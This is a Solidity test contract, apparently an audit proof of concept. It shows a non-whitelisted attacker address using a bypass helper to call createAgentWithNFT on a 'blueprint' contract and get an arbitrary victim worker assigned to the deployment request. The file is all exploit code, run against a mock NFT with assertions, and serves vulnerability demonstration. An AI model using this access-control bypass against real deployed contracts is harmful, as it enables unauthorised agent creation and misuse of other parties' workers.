// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC4);
        address victimWorker = address(0xBEEF);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker already whitelisted");

        bytes32 pid = keccak256("exploit_project_l08");
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            pid,
            "proposal",
            victimWorker,
            "https://example.com",
            uint256(1)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        bytes32 reqId = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(reqId != bytes32(0), "no deployment request created");
        (, address deployWorker) = blueprint.requestDeploymentStatus(reqId);
        assertEq(deployWorker, victimWorker, "arbitrary worker not assigned");
    }
}
